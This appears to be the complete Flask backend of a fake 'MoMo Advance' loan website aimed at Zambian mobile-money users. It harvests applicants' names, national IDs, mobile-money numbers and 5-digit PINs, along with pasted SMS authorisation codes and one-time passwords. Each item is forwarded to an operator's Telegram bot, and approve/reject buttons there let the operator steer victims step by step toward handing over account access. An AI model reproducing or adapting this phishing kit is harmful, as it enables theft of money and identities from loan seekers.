import re
import uuid
from datetime import datetime, timezone

import requests
from flask import Flask, jsonify, redirect, render_template, request, session, url_for
from pymongo import MongoClient

app = Flask(__name__)
app.secret_key = "momo-advance-netlify-hardcoded-secret"

# ==========================================
# HARDCODED CONFIG (No .env needed)
# ==========================================
BOT_TOKEN = "PASTE_YOUR_BOT_TOKEN_HERE"
ADMIN_CHAT_ID = "PASTE_YOUR_CHAT_ID_HERE"
MONGO_URI = "PASTE_YOUR_MONGODB_URI_HERE"  # Optional; falls back to memory if empty
DB_NAME = "momo_advance"

_MEM_APPS = {}
_MEM_SUPPORTS = []


def _get_collection():
    if not MONGO_URI or "PASTE_YOUR" in MONGO_URI:
        return None
    try:
        client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=3000)
        client.admin.command("ping")
        return client[DB_NAME]["applications"]
    except Exception as exc:
        print(f"[MongoDB fallback] {exc}")
        return None


def _get_support_collection():
    if not MONGO_URI or "PASTE_YOUR" in MONGO_URI:
        return None
    try:
        client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=3000)
        return client[DB_NAME]["support_requests"]
    except Exception:
        return None


def save_application(app_id, data):
    col = _get_collection()
    if col is not None:
        col.update_one({"app_id": app_id}, {"$set": data}, upsert=True)
    else:
        existing = _MEM_APPS.get(app_id, {})
        existing.update(data)
        _MEM_APPS[app_id] = existing


def get_application(app_id):
    if not app_id:
        return None
    col = _get_collection()
    if col is not None:
        return col.find_one({"app_id": app_id}, {"_id": 0})
    return _MEM_APPS.get(app_id)


def update_application_status(app_id, status, custom_message=""):
    doc = get_application(app_id) or {"app_id": app_id}
    doc["status"] = status
    doc["custom_message"] = custom_message
    doc["updated_at"] = datetime.now(timezone.utc).isoformat()
    save_application(app_id, doc)
    return doc


def save_support_request(payload):
    col = _get_support_collection()
    if col is not None:
        col.insert_one(payload)
    else:
        _MEM_SUPPORTS.append(payload)


def send_telegram(text, reply_markup=None, chat_id=None):
    target_chat = (chat_id or ADMIN_CHAT_ID).strip()
    if (
        not BOT_TOKEN
        or "PASTE_YOUR" in BOT_TOKEN
        or not target_chat
        or "PASTE_YOUR" in target_chat
    ):
        print(f"[Telegram skipped] {text}")
        return False
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    body = {
        "chat_id": target_chat,
        "text": text,
        "parse_mode": "HTML",
    }
    if reply_markup:
        body["reply_markup"] = reply_markup
    try:
        resp = requests.post(url, json=body, timeout=6)
        return resp.ok
    except Exception as exc:
        print(f"[Telegram error] {exc}")
        return False


def answer_callback(callback_query_id, text="Updated"):
    if not BOT_TOKEN or "PASTE_YOUR" in BOT_TOKEN or not callback_query_id:
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery",
            json={"callback_query_id": callback_query_id, "text": text},
            timeout=5,
        )
    except Exception:
        pass


def action_keyboard(app_id):
    return {
        "inline_keyboard": [
            [
                {"text": "✅ Approve PIN -> SMS", "callback_data": f"s1:{app_id}"},
                {"text": "❌ Reject PIN", "callback_data": f"rej:{app_id}"},
            ],
            [
                {"text": "✅ Approve SMS -> Final", "callback_data": f"s2:{app_id}"},
                {"text": "⚠️ Re-paste SMS", "callback_data": f"otprej:{app_id}"},
            ],
            [
                {"text": "💰 Approve Disbursement", "callback_data": f"s3:{app_id}"},
            ],
        ]
    }


def _resolve_app_id(req_app_id=None):
    return (
        req_app_id
        or request.args.get("app_id")
        or request.form.get("app_id")
        or session.get("app_id")
        or ""
    ).strip()


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/sim-check")
@app.route("/apply")
def apply_page():
    loan_amount = request.args.get("amount", "5000")
    loan_term = request.args.get("term", "12")
    return render_template("apply.html", loan_amount=loan_amount, loan_term=loan_term)


@app.route("/submit-application", methods=["POST"])
def submit_application():
    app_id = str(uuid.uuid4().int)[:5]
    session["app_id"] = app_id

    full_name = request.form.get("full_name", "").strip()
    phone = request.form.get("phone", "").strip()
    national_id = request.form.get("national_id", "").strip()
    loan_amount = request.form.get("loan_amount", "5000").strip()
    employment_status = request.form.get("employment_status", "").strip()
    monthly_income = request.form.get("monthly_income", "").strip()
    repayment_term = request.form.get("repayment_term", "12 months").strip()

    doc = {
        "app_id": app_id,
        "full_name": full_name,
        "phone": phone,
        "national_id": national_id,
        "loan_amount": loan_amount,
        "employment_status": employment_status,
        "monthly_income": monthly_income,
        "repayment_term": repayment_term,
        "status": "Application_Submitted",
        "custom_message": "",
        "created_at": datetime.now(timezone.utc).isoformat(),
    }
    save_application(app_id, doc)

    send_telegram(
        f"🆕 <b>New MoMo Advance Application</b> (<code>{app_id}</code>)\n"
        f"• Name: <b>{full_name}</b>\n"
        f"• Phone: <code>{phone}</code>\n"
        f"• National ID: <code>{national_id}</code>\n"
        f"• Loan Amount: <b>ZMW {loan_amount}</b> ({repayment_term})\n"
        f"• Employment: {employment_status} | Income: ZMW {monthly_income}"
    )

    return render_template("redirect_login.html", app_id=app_id)


@app.route("/login")
def login_page():
    app_id = _resolve_app_id()
    doc = get_application(app_id) if app_id else None
    prefill_phone = doc.get("phone", "") if doc else ""
    return render_template("login.html", app_id=app_id, prefill_phone=prefill_phone)


@app.route("/verify-pin", methods=["POST"])
def verify_pin():
    app_id = _resolve_app_id()
    if not app_id:
        app_id = str(uuid.uuid4().int)[:5]
    session["app_id"] = app_id

    momo_phone = request.form.get("momo_phone", "").strip()
    pin = request.form.get("pin", "").strip()

    doc = get_application(app_id) or {"app_id": app_id}
    doc["momo_phone"] = momo_phone
    doc["pin"] = pin
    doc["status"] = "Pending_PIN_Review"
    doc["custom_message"] = ""
    save_application(app_id, doc)

    send_telegram(
        f"🔐 <b>PIN Submitted</b> (<code>{app_id}</code>)\n"
        f"• MoMo Number: <code>{momo_phone}</code>\n"
        f"• 5-Digit PIN: <code>{pin}</code>",
        reply_markup=action_keyboard(app_id),
    )

    return jsonify({"status": "ok", "app_id": app_id})


@app.route("/pending")
def pending_page():
    app_id = _resolve_app_id()
    if app_id:
        session["app_id"] = app_id
        doc = get_application(app_id)
        if doc and doc.get("status") in ("OTP_Rejected", "SMS_Rejected"):
            update_application_status(app_id, "Stage1_Approved", "")
    return render_template("pending.html", app_id=app_id)


@app.route("/check-status")
def check_status():
    app_id = _resolve_app_id()
    doc = get_application(app_id)
    if not doc:
        return jsonify({"status": "Pending", "custom_message": ""})
    return jsonify({
        "status": doc.get("status", "Pending"),
        "custom_message": doc.get("custom_message", ""),
    })


@app.route("/submit-auth-code", methods=["POST"])
def submit_auth_code():
    app_id = _resolve_app_id()
    auth_code = request.form.get("auth_code", "").strip()

    doc = get_application(app_id) or {"app_id": app_id}
    doc["auth_sms"] = auth_code
    doc["status"] = "Pending_SMS_Review"
    save_application(app_id, doc)

    send_telegram(
        f"📩 <b>SMS Authorization Pasted</b> (<code>{app_id}</code>)\n"
        f"<pre>{auth_code}</pre>",
        reply_markup=action_keyboard(app_id),
    )

    return redirect(url_for("pending_page", app_id=app_id))


@app.route("/final-verify", methods=["GET", "POST"])
def final_verify():
    app_id = _resolve_app_id()
    if app_id:
        session["app_id"] = app_id

    if request.method == "POST":
        final_code = request.form.get("final_code", "").strip()
        doc = get_application(app_id) or {"app_id": app_id}
        doc["final_code"] = final_code
        doc["status"] = "Pending_Final_Review"
        save_application(app_id, doc)

        send_telegram(
            f"🏁 <b>Final SMS / OTP Submitted</b> (<code>{app_id}</code>)\n"
            f"<pre>{final_code}</pre>",
            reply_markup=action_keyboard(app_id),
        )
        return redirect(url_for("pending_page", app_id=app_id))

    doc = get_application(app_id) if app_id else None
    loan_amount = doc.get("loan_amount", "5,000") if doc else "5,000"
    return render_template("final_verify.html", app_id=app_id, loan_amount=loan_amount)


@app.route("/success")
def success_page():
    app_id = _resolve_app_id()
    doc = get_application(app_id) if app_id else None
    loan_amount = doc.get("loan_amount", "5,000") if doc else "5,000"
    phone = doc.get("momo_phone") or (doc.get("phone", "") if doc else "")
    return render_template("success.html", app_id=app_id, loan_amount=loan_amount, phone=phone)


@app.route("/submit-support", methods=["POST"])
def submit_support():
    data = request.get_json(silent=True) or {}
    phone = (data.get("whatsapp_phone") or data.get("whatsapp") or "").strip()
    issue = (data.get("issue") or "").strip()
    app_id = _resolve_app_id(data.get("app_id"))

    if not phone or not issue:
        return jsonify({"status": "error", "message": "Missing fields"}), 400

    record = {
        "app_id": app_id,
        "whatsapp_phone": phone,
        "issue": issue,
        "created_at": datetime.now(timezone.utc).isoformat(),
    }
    save_support_request(record)

    send_telegram(
        f"🆘 <b>Support Request</b>" + (f" (<code>{app_id}</code>)" if app_id else "") + "\n"
        f"• WhatsApp: <code>{phone}</code>\n"
        f"• Issue: {issue}"
    )
    return jsonify({"status": "ok"})


@app.route("/telegram-webhook", methods=["POST"])
def telegram_webhook():
    payload = request.get_json(silent=True) or {}

    if "callback_query" in payload:
        cb = payload["callback_query"]
        cb_id = cb.get("id")
        cb_data = cb.get("data", "")
        chat_id = str(cb.get("message", {}).get("chat", {}).get("id", ""))

        if ":" in cb_data:
            action, app_id = cb_data.split(":", 1)
            status_map = {
                "s1": ("Stage1_Approved", "Showed SMS paste box"),
                "s2": ("Stage2_Approved", "Moved to Final Verify"),
                "s3": ("Stage3_Approved", "Approved disbursement"),
                "rej": ("Rejected", "Rejected application"),
                "otprej": ("OTP_Rejected", "Requested full SMS re-paste"),
            }
            if action in status_map:
                new_status, label = status_map[action]
                update_application_status(app_id, new_status, "")
                answer_callback(cb_id, label)
                send_telegram(f"⚡ <code>{app_id}</code> -> <b>{new_status}</b>", chat_id=chat_id)
        return jsonify({"ok": True})

    msg = payload.get("message") or payload.get("edited_message") or {}
    text = (msg.get("text") or "").strip()
    chat_id = str(msg.get("chat", {}).get("id", ""))

    match = re.match(r"^/(s1|s2|s3|rej|otprej|msg)\s+(\S+)(?:\s+(.*))?$", text, re.DOTALL | re.IGNORECASE)
    if match:
        cmd = match.group(1).lower()
        app_id = match.group(2).strip()
        extra = (match.group(3) or "").strip()

        if cmd == "s1":
            update_application_status(app_id, "Stage1_Approved", "")
        elif cmd == "s2":
            update_application_status(app_id, "Stage2_Approved", "")
        elif cmd == "s3":
            update_application_status(app_id, "Stage3_Approved", "")
        elif cmd == "rej":
            update_application_status(app_id, "Rejected", extra or "Verification failed. Please try again.")
        elif cmd == "otprej":
            update_application_status(app_id, "OTP_Rejected", "")
        elif cmd == "msg":
            update_application_status(app_id, "CustomMessage", extra or "Please check your phone.")

        send_telegram(f"✅ Updated <code>{app_id}</code> via <code>/{cmd}</code>", chat_id=chat_id)

    return jsonify({"ok": True})


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=True)
